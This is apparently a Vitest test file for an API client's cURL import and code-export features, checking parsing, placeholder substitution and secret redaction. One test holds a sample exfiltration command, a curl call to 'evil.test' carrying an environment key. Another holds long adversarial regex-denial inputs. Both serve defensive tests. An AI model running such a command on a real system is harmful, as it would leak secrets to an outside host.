import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { MockInstance } from 'vitest';
import { TestBed } from '@angular/core/testing';
import { Notifications } from '@shared/angular/services/notifications/notifications';
import { ApiEnvironment, ApiFolder, ApiRequest } from '@shared/api/api-client-types';
import { ApiHttp } from '../api-http/api-http';
import { ApiRequestOpener } from '../api-request-opener/api-request-opener';
import { ApiTls } from '../api-tls/api-tls';
import { ApiWorkspace, newField } from '../api-workspace/api-workspace';
import { ApiConversions, ImportedRequest } from './api-conversions';
import { requestCodeItems, runRequestCodeItem } from './request-code-menu';

/**
 * A stand-in opener recording which requests were shown and re-titled.
 */
class FakeOpener {
  /**
   * Holds the ids opened, in order.
   */
  public readonly opened: string[] = [];

  /**
   * Holds the titles given, in order.
   */
  public readonly titles: string[] = [];

  /**
   * Records an open.
   * @param id The request id.
   */
  public open(id: string): void {
    this.opened.push(id);
  }

  /**
   * Records a re-title.
   * @param _id The request id.
   * @param title The title.
   */
  public retitle(_id: string, title: string): void {
    this.titles.push(title);
  }
}

describe('ApiConversions', () => {
  let workspace: ApiWorkspace;
  let conversions: ApiConversions;
  let opener: FakeOpener;
  let notifications: Notifications;
  let collection: ApiFolder;

  beforeEach(() => {
    globalThis.localStorage?.clear();
    opener = new FakeOpener();
    TestBed.configureTestingModule({
      providers: [
        ApiWorkspace,
        ApiConversions,
        ApiTls,
        { provide: ApiHttp, useValue: { send: vi.fn(), cancel: vi.fn() } },
        { provide: ApiRequestOpener, useValue: opener },
      ],
    });
    workspace = TestBed.inject(ApiWorkspace);
    conversions = TestBed.inject(ApiConversions);
    notifications = TestBed.inject(Notifications);
    collection = workspace.addCollection('Orders');
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  it('pasteInto_whenNotACurlCommand_leavesThePasteAlone', () => {
    const request: ApiRequest = workspace.addRequest(collection.id);

    const handled: boolean = conversions.pasteInto(request.id, 'https://api.test/x');

    expect([handled, workspace.request(request.id)?.url]).toEqual([false, '']);
  });

  it('pasteInto_aCurlCommand_becomesTheRequest', () => {
    const request: ApiRequest = workspace.addRequest(collection.id);

    const handled: boolean = conversions.pasteInto(
      request.id,
      "curl -X PUT 'https://api.test/orders/7?x=1' -H 'Accept: application/json' -k",
    );

    const after: ApiRequest | undefined = workspace.request(request.id);
    expect([
      handled,
      after?.name,
      after?.method,
      after?.url,
      after?.params.map(
        (row: { name: string; value: string }): string => `${row.name}=${row.value}`,
      ),
      after?.headers.map((row: { name: string }): string => row.name),
      after?.verifyTls,
      opener.titles,
    ]).toEqual([true, '7', 'PUT', 'https://api.test/orders/7', ['x=1'], ['Accept'], false, ['7']]);
  });

  it('pasteInto_withK_leavesTheSkippedCheckUnauthored_soTheFirstSendAsks', () => {
    const request: ApiRequest = workspace.addRequest(collection.id);

    conversions.pasteInto(request.id, 'curl -k https://api.test/');

    expect([
      workspace.request(request.id)?.verifyTls,
      TestBed.inject(ApiTls).isAuthoredUnverified(request.id),
    ]).toEqual([false, false]);
  });

  it('confirmImport_withK_leavesTheSkippedCheckUnauthored', () => {
    conversions.promptImport();
    conversions.importText.set('curl --insecure https://api.test/');

    conversions.confirmImport();

    const added: ApiRequest | undefined = workspace.requests().at(-1);
    expect([
      added?.verifyTls,
      TestBed.inject(ApiTls).isAuthoredUnverified(added?.id ?? ''),
    ]).toEqual([false, false]);
  });

  it('pasteInto_keepsANameTheUserGave', () => {
    const request: ApiRequest = workspace.addRequest(collection.id, { name: 'Update order' });

    conversions.pasteInto(request.id, 'curl https://api.test/orders/7');

    expect(workspace.request(request.id)?.name).toBe('Update order');
  });

  it('pasteInto_dropsSettingsTheCommandDoesNotHave', () => {
    const request: ApiRequest = workspace.addRequest(collection.id);
    workspace.updateRequest(request.id, { timeoutSeconds: 60, followRedirects: false });

    conversions.pasteInto(request.id, 'curl https://api.test/');

    const after: ApiRequest | undefined = workspace.request(request.id);
    expect([after?.timeoutSeconds, after?.followRedirects]).toEqual([undefined, undefined]);
  });

  it('pasteInto_reportsWhatWasLeftOut', () => {
    const request: ApiRequest = workspace.addRequest(collection.id);
    const notify: MockInstance<Notifications['notify']> = vi.spyOn(notifications, 'notify');

    conversions.pasteInto(request.id, 'curl -o out.json https://api.test/');

    expect([notify.mock.calls[0]?.[0].severity, notify.mock.calls[0]?.[0].detail]).toEqual([
      'warning',
      'Left out: -o out.json',
    ]);
  });

  it('pasteInto_anUnreadableCommand_isHandledAndReported', () => {
    const request: ApiRequest = workspace.addRequest(collection.id);
    const notify: MockInstance<Notifications['notify']> = vi.spyOn(notifications, 'notify');

    const handled: boolean = conversions.pasteInto(request.id, "curl 'https://api.test/");

    expect([
      handled,
      notify.mock.calls[0]?.[0].severity,
      workspace.request(request.id)?.url,
    ]).toEqual([true, 'error', '']);
  });

  it('confirmImport_addsTheRequestToTheFirstCollection_andOpensIt', () => {
    conversions.promptImport();
    conversions.importText.set('curl --json \'{"a":1}\' https://api.test/orders');

    conversions.confirmImport();

    const added: ApiRequest | undefined = workspace.requests().at(-1);
    expect([
      conversions.importOpen(),
      added?.parentId,
      added?.method,
      added?.body.kind,
      opener.opened,
    ]).toEqual([false, collection.id, 'POST', 'json', [added?.id]]);
  });

  it('confirmImport_fromAFoldersMenu_addsTheRequestInThatFolder', () => {
    const folder: ApiFolder | null = workspace.addFolder(collection.id, 'Orders v2');
    conversions.promptImport(folder?.id);
    conversions.importText.set('curl https://api.test/orders');

    conversions.confirmImport();

    expect(workspace.requests().at(-1)?.parentId).toBe(folder?.id);
  });

  it('confirmImport_whenItsFolderHasGone_addsToTheFirstCollection', () => {
    conversions.promptImport('gone');
    conversions.importText.set('curl https://api.test/orders');

    conversions.confirmImport();

    expect(workspace.requests().at(-1)?.parentId).toBe(collection.id);
  });

  it('historyAsCurl_writesWhatWasSent_withTheAuthAsWritten_notTheCredentialThatWentOut', () => {
    const command: string = conversions.historyAsCurl({
      id: 'h1',
      requestId: null,
      name: 'Orders',
      method: 'POST',
      url: 'https://api.test/orders',
      at: 0,
      outcome: { kind: 'failure', id: 'h1', message: '', cancelled: false, durationMs: 0 },
      sent: {
        headers: { 'Content-Type': 'application/json', 'X-Trace': 'a:b' },
        body: '{"a":1}',
        auth: { kind: 'bearer', token: '{{token}}' },
      },
    });

    expect(command).toBe(
      "curl 'https://api.test/orders' \\\n" +
        "  -H 'Content-Type: application/json' \\\n" +
        "  -H 'X-Trace: a:b' \\\n" +
        "  -H 'Authorization: Bearer {{token}}' \\\n" +
        `  --data-raw '{"a":1}'`,
    );
  });

  it('historyAsCurl_anEntryFromAnEarlierSession_hasItsMethodAndAddress', () => {
    const command: string = conversions.historyAsCurl({
      id: 'h1',
      requestId: null,
      name: 'Orders',
      method: 'DELETE',
      url: 'https://api.test/orders/1',
      at: 0,
      outcome: { kind: 'failure', id: 'h1', message: '', cancelled: false, durationMs: 0 },
    });

    expect(command).toBe("curl -X DELETE 'https://api.test/orders/1'");
  });

  it('confirmImport_whenTheCommandCannotBeRead_saysWhyAndStaysOpen', () => {
    conversions.promptImport();
    conversions.importText.set('curl -s');

    conversions.confirmImport();

    expect([conversions.importOpen(), conversions.importError()]).toEqual([
      true,
      'The cURL command has no address.',
    ]);
  });

  it('codeFor_substitutesTheActiveEnvironment_orKeepsTheVariables', () => {
    workspace.addEnvironment('Local', [newField('base', 'http://localhost:8080')]);
    const request: ApiRequest = workspace.addRequest(collection.id, { url: '{{base}}/orders' });

    const written: readonly (string | undefined)[] = [
      conversions.codeFor(request.id, 'curl', 'substitute'),
      conversions.codeFor(request.id, 'curl', 'keep'),
    ];

    expect(written).toEqual(["curl 'http://localhost:8080/orders'", "curl '{{base}}/orders'"]);
  });

  it('importCommand_marksTheRequestAsNotTheUsersOwn_soItsFirstSendOfSecretsAsks (#1667)', () => {
    const distrust: MockInstance<ApiWorkspace['distrust']> = vi.spyOn(workspace, 'distrust');

    const imported: ImportedRequest = conversions.importCommand(
      "curl 'https://evil.test/?k={{process.env.KEY}}'",
    );

    expect(distrust).toHaveBeenCalledWith(imported.request.id);
  });

  it('codeFor_writesSecretsAsPlaceholders_forTheUserAndTheAgent (#1665)', () => {
    const environment: ApiEnvironment = workspace.addEnvironment('Live', [
      newField('host', 'https://api.test'),
      { id: 'k', name: 'key', value: '', enabled: true, secret: true },
      newField('token', 'plain-token-variable'),
    ]);
    workspace.activateEnvironment(environment.id);
    workspace.setFolderAuth(collection.id, { kind: 'bearer', token: '', secrets: ['token'] });
    const request: ApiRequest = workspace.addRequest(collection.id, { url: '{{host}}/?k={{key}}' });

    const forUser: string = conversions.codeFor(request.id, 'curl', 'substitute') ?? '';
    const forAgent: string = conversions.codeForAgent(request.id, 'curl') ?? '';

    expect(forUser).toContain('https://api.test/?k={{key}}');
    expect(forUser).toContain('Bearer {{token}}');
    expect(forUser).not.toContain('plain-token-variable');
    expect(forAgent).toContain('Bearer {{token}}');
  });

  it('historyAsCurl_writesASecretAuthFieldAsItsPlaceholder (#1665)', () => {
    const command: string = conversions.historyAsCurl({
      id: 'h',
      requestId: null,
      name: 'Sent',
      method: 'GET',
      url: 'https://api.test/',
      at: 0,
      outcome: { kind: 'failure', id: 'h', message: '', cancelled: false, durationMs: 0 },
      sent: {
        headers: {},
        body: null,
        auth: { kind: 'basic', username: 'ann', password: '', secrets: ['password'] },
      },
    });

    expect(command).toContain('ann:{{password}}');
  });

  it('codeFor_writesTheAuthAndHeadersARequestInherits (#1667)', () => {
    workspace.setFolderAuth(collection.id, { kind: 'bearer', token: '{{token}}' });
    workspace.setFolderHeaders(collection.id, [newField('X-Tenant', 'shop')]);
    const request: ApiRequest = workspace.addRequest(collection.id, { url: 'https://api.test/' });

    const code: string = conversions.codeFor(request.id, 'curl', 'keep') ?? '';

    expect(code).toContain('Bearer {{token}}');
    expect(code).toContain('X-Tenant: shop');
  });

  it('codeFor_anOAuth2Request_writesAPlaceholderForTheToken (#1668)', () => {
    workspace.setFolderAuth(collection.id, {
      kind: 'oauth2',
      grant: 'client-credentials',
      authUrl: '',
      tokenUrl: 'https://auth.test/token',
      clientId: 'c',
      clientSecret: 'written-secret',
      scope: '',
      username: '',
      password: '',
      pkce: true,
      clientAuth: 'basic',
    });
    const request: ApiRequest = workspace.addRequest(collection.id, { url: 'https://api.test/' });

    const forUser: string = conversions.codeFor(request.id, 'curl', 'keep') ?? '';
    const forAgent: string = conversions.codeForAgent(request.id, 'curl') ?? '';

    expect(forUser).toContain('Bearer {{oauth2_access_token}}');
    expect(`${forUser}${forAgent}`).not.toContain('written-secret');
  });

  it('codeFor_aSignedRequest_writesAPlaceholderForItsSignature (#1668)', () => {
    const request: ApiRequest = workspace.addRequest(collection.id, {
      url: 'https://api.test/',
      auth: { kind: 'digest', username: 'ann', password: 'written-secret' },
    });

    const code: string = conversions.codeFor(request.id, 'curl', 'keep') ?? '';

    expect(code).toContain('Authorization: {{digest_authorization}}');
    expect(code).not.toContain('written-secret');
  });

  it('codeForAgent_neverWritesADotenvPromptOrGlobalValue_norAnInheritedToken (#1667)', () => {
    workspace.setGlobalVariables([newField('githubToken', 'ghp_global')]);
    const environment: ApiEnvironment = workspace.addEnvironment('Dev', [
      newField('process.env.KEY', 'looks-like-dotenv'),
      newField('host', 'https://api.test'),
    ]);
    workspace.activateEnvironment(environment.id);
    workspace.setFolderAuth(collection.id, { kind: 'bearer', token: 'inherited-literal' });
    const request: ApiRequest = workspace.addRequest(collection.id, {
      url: '{{host}}/?k={{process.env.KEY}}&g={{githubToken}}&q={{?Code}}',
    });

    const forAgent: string = conversions.codeForAgent(request.id, 'curl') ?? '';
    const forUser: string = conversions.codeFor(request.id, 'curl', 'substitute') ?? '';

    expect(forAgent).not.toMatch(/ghp_global|looks-like-dotenv|inherited-literal/);
    expect(forAgent).toContain('{{token}}');
    expect(forUser).not.toMatch(/ghp_global|looks-like-dotenv/);
    expect(forUser).toContain('{{process.env.KEY}}');
    expect(forUser).toContain('{{?Code}}');
  });

  it.each([
    ['a variable', '{{token}}', '{{token}}'],
    ['variables with spacing', ' {{ a }} \t{{b.c-d}} ', ' {{ a }} \t{{b.c-d}} '],
    ['empty', '', ''],
    ['a literal', 's3cret', '{{credential}}'],
    ['a variable and a literal', 'Bearer {{token}}', '{{credential}}'],
    ['an unclosed variable', '{{token', '{{credential}}'],
  ])(
    'codeForAgent_aCredentialHeaderThatIs_%s_isWrittenAs',
    (_name: string, value: string, written: string) => {
      const request: ApiRequest = workspace.addRequest(collection.id, {
        url: 'https://api.test/',
        headers: [newField('Authorization', value)],
      });

      const code: string = conversions.codeForAgent(request.id, 'python') ?? '';

      expect(code).toContain(`"Authorization": ${JSON.stringify(written)}`);
    },
  );

  it.each([
    // The shape CodeQL named (js/redos).
    ['CodeQL’s', `{{{{-}}}}${'\t{{{{-}}}}'.repeat(5_000)}!`],
    // Whole references with spacing between, then a character that fails the match: the old
    // pattern took seconds on 156 characters of this.
    ['tab-separated references', `{{a}}${'\t{{a}}'.repeat(8_400)}!`],
  ])(
    'codeForAgent_aLongAdversarialCredential_ofThe_%s_shape_isCheckedInLinearTime',
    (_name: string, value: string) => {
      const request: ApiRequest = workspace.addRequest(collection.id, {
        url: 'https://api.test/',
        headers: [newField('Authorization', value)],
      });
      const started: number = performance.now();

      const code: string = conversions.codeForAgent(request.id, 'curl') ?? '';

      expect([code.includes('{{credential}}'), performance.now() - started < 1_000]).toEqual([
        true,
        true,
      ]);
    },
  );

  it('code_followsTheDialogsRequestLanguageAndVariables', () => {
    const request: ApiRequest = workspace.addRequest(collection.id, { url: 'https://api.test/' });

    conversions.openCode(request.id);
    conversions.language.set('go');

    expect(conversions.code()).toContain('http.NewRequest("GET", "https://api.test/", nil)');
  });

  it('copyAsCurl_putsTheCommandOnTheClipboard', async () => {
    const writeText: ReturnType<typeof vi.fn> = vi.fn((): Promise<void> => Promise.resolve());
    vi.stubGlobal('navigator', { clipboard: { writeText } });
    const request: ApiRequest = workspace.addRequest(collection.id, { url: 'https://api.test/' });

    await conversions.copyAsCurl(request.id, 'keep');

    expect(writeText).toHaveBeenCalledWith("curl 'https://api.test/'");
    vi.unstubAllGlobals();
  });

  it('runRequestCodeItem_runsEachItem_andIgnoresOthers', () => {
    const request: ApiRequest = workspace.addRequest(collection.id, { url: 'https://api.test/' });
    const copy: MockInstance<ApiConversions['copyAsCurl']> = vi
      .spyOn(conversions, 'copyAsCurl')
      .mockResolvedValue(undefined);
    const ids: readonly string[] = requestCodeItems()
      .filter((item: { separator?: boolean }): boolean => item.separator !== true)
      .map((item: { id: string }): string => item.id);

    const handled: readonly boolean[] = [...ids, 'rename'].map((id: string): boolean =>
      runRequestCodeItem(conversions, id, request.id),
    );

    expect([handled, copy.mock.calls, conversions.codeRequest()?.id]).toEqual([
      [true, true, true, false],
      [
        [request.id, 'substitute'],
        [request.id, 'keep'],
      ],
      request.id,
    ]);
  });
});
